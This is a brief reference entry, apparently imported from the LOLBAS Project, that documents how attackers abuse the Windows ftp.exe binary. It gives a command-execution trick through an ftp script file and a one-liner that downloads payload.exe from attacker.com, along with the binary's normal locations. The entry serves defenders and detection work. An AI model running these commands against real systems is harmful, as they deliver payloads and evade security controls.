---
title: "Ftp.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# Ftp.exe

A binary designed for connecting to FTP servers

## How attackers use it
- **Execute** (T1202): Executes the commands you put inside the text file.
  `echo !{CMD} > ftpcommands.txt && ftp -s:ftpcommands.txt`
- **Download** (T1105): Download
  `cmd.exe /c "@echo open attacker.com 21>ftp.txt&@echo USER attacker>>ftp.txt&@echo PASS PaSsWoRd>>ftp.txt&@echo binary>>ftp.txt&@echo GET /payload.exe>>ftp.txt&@echo quit>>ftp.txt&@ftp -s:ftp.txt -v"`

## Normal locations
- `C:\Windows\System32\ftp.exe`
- `C:\Windows\SysWOW64\ftp.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
